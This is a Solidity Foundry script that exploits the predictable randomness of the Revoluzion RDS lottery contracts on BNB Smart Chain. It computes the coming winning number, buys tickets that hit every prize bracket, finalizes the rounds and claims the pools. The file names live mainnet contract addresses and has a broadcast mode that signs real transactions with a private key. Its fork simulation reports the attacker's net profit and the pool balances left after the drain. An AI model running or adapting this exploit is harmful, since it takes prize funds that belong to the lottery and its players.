// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// EX-410 Revoluzion RDS guarded execution script (BSC chain id 56).
// DEFAULT IS DRY-RUN / FORK SIMULATION. Broadcast requires run.sh --broadcast,
// CONFIRM_BROADCAST=YES and PRIVATE_KEY from env only. Never stores keys.
// 1-day maturity: kickoff -> wait >=86,400s -> finalize -> claim.

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function envOr(string calldata name, bool defaultValue) external view returns (bool);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender, address txOrigin) external;
    function startPrank(address msgSender, address txOrigin) external;
    function stopPrank() external;
    function store(address target, bytes32 slot, bytes32 value) external;
    function warp(uint256 newTimestamp) external;
    function roll(uint256 newHeight) external;
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IRandomNumberGenerator {
    function keyHash() external view returns (bytes32);
    function viewRandomResult() external view returns (uint32);
}

struct Lottery {
    uint8 status;
    uint256 startTime;
    uint256 endTime;
    uint256 priceTicketInToken;
    uint256 discountDivisor;
    uint256[6] rewardsBreakdown;
    uint256 treasuryFee;
    uint256[6] tokenPerBracket;
    uint256[6] countWinnersPerBracket;
    uint256 firstTicketId;
    uint256 firstTicketIdNextLottery;
    uint256 amountCollectedInToken;
    uint32 finalNumber;
}

interface IRevoluzionRDS {
    function currentLotteryId() external view returns (uint256);
    function currentTicketId() external view returns (uint256);
    function lotteryToken() external view returns (address);
    function randomGenerator() external view returns (address);
    function userInitiateLotteryFinalize(uint256 idLottery) external;
    function buyTickets(uint256 idLottery, uint32[] calldata ticketNumbers) external;
    function claimTickets(uint256 idLottery, uint256[] calldata idsTicket, uint32[] calldata brackets) external;
    function viewLottery(uint256 idLottery) external view returns (Lottery memory);
}

contract RevoluzionRdsOps {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant PIN = 142311845;
    address constant RDS_BUSD = 0xD4D1966740Dce06C0d1ca5C542e134BFB14062c8;
    address constant RNG_BUSD = 0x43dA1e5efb255e6323Ba2C17F57304A434d25071;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    address constant RDS_USDT = 0x2e1C15023B53B2e9C3d22ee7f3AB4Fa33a10d369;
    address constant RNG_USDT = 0x35133F6cC40c9A0eEA87DA2B170b10C5E7e919ff;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;

    bytes32 constant H_RDS_BUSD = 0x2d669da8e51be24bd3b64a482f297324a953e07a484f2f4becd6e65a27186c94;
    bytes32 constant H_RDS_USDT = 0x95b346a2dedb6431865dd36f135c571f942901bf317f76604d4e65c1c1853ffc;
    bytes32 constant H_RNG_BUSD = 0xf19185642d77a25a7416b54c1129449a0bcbdc493209cf3beac6b47da94ac9ee;
    bytes32 constant H_RNG_USDT = 0x5c546496b92e41cb48cb87c7a6f2de190eb5d7c4ca0d98a94df7b3e2dd7a7014;

    address constant SIM_ATTACKER = address(0xBEEF);
    uint256 constant BUSD_FUND = 100 ether;
    uint256 constant USDT_FUND = 100 ether;

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);

    function _emit(string memory k, uint256 v) internal { emit log_named_uint(k, v); }
    function _emitS(string memory k, string memory v) internal { emit log_named_string(k, v); }

    function _predictFinal(bytes32 keyHash, uint256 idLottery, uint256 ticketIdAtClose) internal pure returns (uint32) {
        uint256 seed = uint256(keccak256(abi.encodePacked(idLottery, ticketIdAtClose)));
        bytes32 requestId = keccak256(abi.encodePacked(keyHash, seed));
        return uint32(1_000_000 + (uint256(requestId) % 1_000_000));
    }

    function _digits(uint256 j) internal pure returns (uint256) {
        uint256 d = 1;
        for (uint256 i = 0; i < j; i++) d *= 10;
        return d;
    }

    function _buildTickets(uint32 finalNumber) internal pure returns (uint32[] memory nums) {
        nums = new uint32[](6);
        for (uint256 j = 0; j < 6; j++) {
            if (j == 5) { nums[j] = finalNumber; continue; }
            uint256 mod = _digits(j + 1);
            uint256 suffix = uint256(finalNumber) % mod;
            uint256 d = (uint256(finalNumber) / mod) % 10;
            bool found = false;
            for (uint256 step = 1; step <= 9 && !found; step++) {
                uint256 diff = (d + step) % 10;
                uint256 n = 1_000_000 + diff * mod + suffix;
                if (n < 1_000_000 || n > 1_999_999) continue;
                bool dup = false;
                for (uint256 k = 0; k < j; k++) { if (nums[k] == uint32(n)) dup = true; }
                if (!dup) { nums[j] = uint32(n); found = true; }
            }
            require(found, "ticket build failed");
        }
    }

    function _codeHash(address a) internal view returns (bytes32 h) { assembly { h := extcodehash(a) } }

    function _preflightLive() internal view {
        require(block.chainid == 56, "wrong chain: expected BSC 56");
        require(_codeHash(RDS_BUSD) == H_RDS_BUSD, "RDS_BUSD code changed");
        require(_codeHash(RDS_USDT) == H_RDS_USDT, "RDS_USDT code changed");
        require(_codeHash(RNG_BUSD) == H_RNG_BUSD, "RNG_BUSD code changed");
        require(_codeHash(RNG_USDT) == H_RNG_USDT, "RNG_USDT code changed");
        require(IRandomNumberGenerator(RNG_BUSD).keyHash() == 0x1909f7d3020a2dbdcce0b3fe7fb6df3be5261950f463f6831d859a7ea367f05f, "BUSD keyHash changed");
        require(IRandomNumberGenerator(RNG_USDT).keyHash() == 0xb8e5ee154332fbef1fc309ba324eecdfe4df42100d3d589b548a799f7b263481, "USDT keyHash changed");
        require(IRevoluzionRDS(RDS_BUSD).lotteryToken() == BUSD, "BUSD token changed");
        require(IRevoluzionRDS(RDS_USDT).lotteryToken() == USDT, "USDT token changed");
        require(IRevoluzionRDS(RDS_BUSD).randomGenerator() == RNG_BUSD, "BUSD RNG changed");
        require(IRevoluzionRDS(RDS_USDT).randomGenerator() == RNG_USDT, "USDT RNG changed");
    }

    function run() external {
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL env required");
        string memory op = vm.envOr("OP", string("simulate"));
        bool dryRun = vm.envOr("DRY_RUN", true);
        _preflightLive();

        if (dryRun) {
            if (keccak256(bytes(op)) == keccak256(bytes("simulate"))) {
                _simulate(rpc);
            } else {
                _emitS("mode", "DRY_RUN_PREFLIGHT_ONLY");
                _emitS("op", op);
                _emit("rds_busd_currentLotteryId", IRevoluzionRDS(RDS_BUSD).currentLotteryId());
                _emit("rds_usdt_currentLotteryId", IRevoluzionRDS(RDS_USDT).currentLotteryId());
                _emit("busd_pool_balance", IERC20(BUSD).balanceOf(RDS_BUSD));
                _emit("usdt_pool_balance", IERC20(USDT).balanceOf(RDS_USDT));
            }
            return;
        }

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        require(sender != address(0), "bad PRIVATE_KEY");

        if (keccak256(bytes(op)) == keccak256(bytes("kickoff"))) {
            require(IRevoluzionRDS(RDS_BUSD).currentLotteryId() == 9, "BUSD round != 9");
            require(IRevoluzionRDS(RDS_USDT).currentLotteryId() == 4, "USDT round != 4");
            require(IRevoluzionRDS(RDS_BUSD).viewLottery(9).status == 1, "BUSD round 9 not Open");
            require(IRevoluzionRDS(RDS_USDT).viewLottery(4).status == 1, "USDT round 4 not Open");
            require(block.timestamp > IRevoluzionRDS(RDS_BUSD).viewLottery(9).endTime, "BUSD round 9 not expired");
            require(block.timestamp > IRevoluzionRDS(RDS_USDT).viewLottery(4).endTime, "USDT round 4 not expired");
            vm.startBroadcast(pk);
            IRevoluzionRDS(RDS_BUSD).userInitiateLotteryFinalize(9);
            IRevoluzionRDS(RDS_USDT).userInitiateLotteryFinalize(4);
            vm.stopBroadcast();
        } else if (keccak256(bytes(op)) == keccak256(bytes("buy"))) {
            require(IRevoluzionRDS(RDS_BUSD).currentLotteryId() == 10, "BUSD round != 10");
            require(IRevoluzionRDS(RDS_USDT).currentLotteryId() == 5, "USDT round != 5");
            require(IRevoluzionRDS(RDS_BUSD).viewLottery(10).status == 1, "BUSD round 10 not Open");
            require(IRevoluzionRDS(RDS_USDT).viewLottery(5).status == 1, "USDT round 5 not Open");
            require(block.timestamp < IRevoluzionRDS(RDS_BUSD).viewLottery(10).endTime, "BUSD round 10 ended");
            require(block.timestamp < IRevoluzionRDS(RDS_USDT).viewLottery(5).endTime, "USDT round 5 ended");
            uint32 predB = _predictFinal(IRandomNumberGenerator(RNG_BUSD).keyHash(), 10, IRevoluzionRDS(RDS_BUSD).currentTicketId() + 6);
            uint32 predU = _predictFinal(IRandomNumberGenerator(RNG_USDT).keyHash(), 5, IRevoluzionRDS(RDS_USDT).currentTicketId() + 6);
            uint32[] memory tB = _buildTickets(predB);
            uint32[] memory tU = _buildTickets(predU);
            _emit("predicted_BUSD_final", predB);
            _emit("predicted_USDT_final", predU);
            require(IERC20(BUSD).balanceOf(sender) >= 5.94 ether, "insufficient BUSD (need 5.94)");
            require(IERC20(USDT).balanceOf(sender) >= 0.597 ether, "insufficient USDT (need 0.597)");
            vm.startBroadcast(pk);
            if (IERC20(BUSD).allowance(sender, RDS_BUSD) < 5.94 ether) IERC20(BUSD).approve(RDS_BUSD, type(uint256).max);
            if (IERC20(USDT).allowance(sender, RDS_USDT) < 0.597 ether) IERC20(USDT).approve(RDS_USDT, type(uint256).max);
            IRevoluzionRDS(RDS_BUSD).buyTickets(10, tB);
            IRevoluzionRDS(RDS_USDT).buyTickets(5, tU);
            vm.stopBroadcast();
        } else if (keccak256(bytes(op)) == keccak256(bytes("finalize"))) {
            require(IRevoluzionRDS(RDS_BUSD).currentLotteryId() == 10, "BUSD round != 10");
            require(IRevoluzionRDS(RDS_USDT).currentLotteryId() == 5, "USDT round != 5");
            require(IRevoluzionRDS(RDS_BUSD).currentTicketId() == 23, "BUSD ticket id changed (competitor bought) - ABORT");
            require(IRevoluzionRDS(RDS_USDT).currentTicketId() == 57, "USDT ticket id changed (competitor bought) - ABORT");
            require(block.timestamp > IRevoluzionRDS(RDS_BUSD).viewLottery(10).endTime, "BUSD round 10 not ended");
            require(block.timestamp > IRevoluzionRDS(RDS_USDT).viewLottery(5).endTime, "USDT round 5 not ended");
            vm.startBroadcast(pk);
            IRevoluzionRDS(RDS_BUSD).userInitiateLotteryFinalize(10);
            IRevoluzionRDS(RDS_USDT).userInitiateLotteryFinalize(5);
            vm.stopBroadcast();
        } else if (keccak256(bytes(op)) == keccak256(bytes("claim"))) {
            require(IRevoluzionRDS(RDS_BUSD).currentLotteryId() == 11, "BUSD round != 11");
            require(IRevoluzionRDS(RDS_USDT).currentLotteryId() == 6, "USDT round != 6");
            require(IRevoluzionRDS(RDS_BUSD).viewLottery(10).status == 3, "BUSD round 10 not Claimable");
            require(IRevoluzionRDS(RDS_USDT).viewLottery(5).status == 3, "USDT round 5 not Claimable");
            require(IRevoluzionRDS(RDS_BUSD).viewLottery(10).finalNumber == 1215116, "BUSD final != predicted 1215116 - ABORT");
            require(IRevoluzionRDS(RDS_USDT).viewLottery(5).finalNumber == 1222698, "USDT final != predicted 1222698 - ABORT");
            uint256[] memory idsB = new uint256[](6);
            uint256[] memory idsU = new uint256[](6);
            uint32[] memory br = new uint32[](6);
            for (uint256 i = 0; i < 6; i++) { idsB[i] = 17 + i; idsU[i] = 51 + i; br[i] = uint32(i); }
            vm.startBroadcast(pk);
            IRevoluzionRDS(RDS_BUSD).claimTickets(10, idsB, br);
            IRevoluzionRDS(RDS_USDT).claimTickets(5, idsU, br);
            vm.stopBroadcast();
        } else {
            revert("unknown OP (simulate|kickoff|buy|finalize|claim)");
        }
    }

    function _simulate(string memory rpc) internal {
        vm.createSelectFork(rpc, PIN);
        require(block.chainid == 56, "fork chain != 56");
        require(IRevoluzionRDS(RDS_BUSD).currentLotteryId() == 9, "fork state changed");
        _emit("sim_pin_block", block.number);
        _emit("sim_pin_timestamp", block.timestamp);
        uint256 bBalBefore = IERC20(BUSD).balanceOf(RDS_BUSD);
        uint256 uBalBefore = IERC20(USDT).balanceOf(RDS_USDT);
        _emit("sim_busd_pool_before", bBalBefore);
        _emit("sim_usdt_pool_before", uBalBefore);

        vm.store(BUSD, keccak256(abi.encode(SIM_ATTACKER, uint256(1))), bytes32(BUSD_FUND));
        vm.store(USDT, keccak256(abi.encode(SIM_ATTACKER, uint256(1))), bytes32(USDT_FUND));
        vm.startPrank(SIM_ATTACKER, SIM_ATTACKER);
        IRevoluzionRDS(RDS_BUSD).userInitiateLotteryFinalize(9);
        IRevoluzionRDS(RDS_USDT).userInitiateLotteryFinalize(4);
        uint32 pB = _predictFinal(IRandomNumberGenerator(RNG_BUSD).keyHash(), 10, IRevoluzionRDS(RDS_BUSD).currentTicketId() + 6);
        uint32 pU = _predictFinal(IRandomNumberGenerator(RNG_USDT).keyHash(), 5, IRevoluzionRDS(RDS_USDT).currentTicketId() + 6);
        IERC20(BUSD).approve(RDS_BUSD, type(uint256).max);
        IERC20(USDT).approve(RDS_USDT, type(uint256).max);
        uint256 bBefore = IERC20(BUSD).balanceOf(SIM_ATTACKER);
        uint256 uBefore = IERC20(USDT).balanceOf(SIM_ATTACKER);
        IRevoluzionRDS(RDS_BUSD).buyTickets(10, _buildTickets(pB));
        IRevoluzionRDS(RDS_USDT).buyTickets(5, _buildTickets(pU));
        uint256 bCost = bBefore - IERC20(BUSD).balanceOf(SIM_ATTACKER);
        uint256 uCost = uBefore - IERC20(USDT).balanceOf(SIM_ATTACKER);
        uint256 endTime = IRevoluzionRDS(RDS_BUSD).viewLottery(10).endTime;
        vm.warp(endTime + 1);
        vm.roll(block.number + 1);
        IRevoluzionRDS(RDS_BUSD).userInitiateLotteryFinalize(10);
        IRevoluzionRDS(RDS_USDT).userInitiateLotteryFinalize(5);
        require(IRevoluzionRDS(RDS_BUSD).viewLottery(10).finalNumber == pB, "BUSD prediction mismatch");
        require(IRevoluzionRDS(RDS_USDT).viewLottery(5).finalNumber == pU, "USDT prediction mismatch");
        uint256[] memory idsB = new uint256[](6);
        uint256[] memory idsU = new uint256[](6);
        uint32[] memory br = new uint32[](6);
        for (uint256 i = 0; i < 6; i++) { idsB[i] = 17 + i; idsU[i] = 51 + i; br[i] = uint32(i); }
        uint256 bPre = IERC20(BUSD).balanceOf(SIM_ATTACKER);
        uint256 uPre = IERC20(USDT).balanceOf(SIM_ATTACKER);
        IRevoluzionRDS(RDS_BUSD).claimTickets(10, idsB, br);
        IRevoluzionRDS(RDS_USDT).claimTickets(5, idsU, br);
        uint256 bPayout = IERC20(BUSD).balanceOf(SIM_ATTACKER) - bPre;
        uint256 uPayout = IERC20(USDT).balanceOf(SIM_ATTACKER) - uPre;
        vm.stopPrank();
        _emit("sim_predicted_BUSD_final", pB);
        _emit("sim_predicted_USDT_final", pU);
        _emit("sim_busd_ticket_cost", bCost);
        _emit("sim_busd_payout", bPayout);
        _emit("sim_busd_net_profit", bPayout - bCost);
        _emit("sim_usdt_ticket_cost", uCost);
        _emit("sim_usdt_payout", uPayout);
        _emit("sim_usdt_net_profit", uPayout - uCost);
        _emit("sim_busd_pool_after", IERC20(BUSD).balanceOf(RDS_BUSD));
        _emit("sim_usdt_pool_after", IERC20(USDT).balanceOf(RDS_USDT));
        _emitS("mode", "DRY_RUN_FORK_SIMULATION_ONLY_NO_BROADCAST");
    }
}
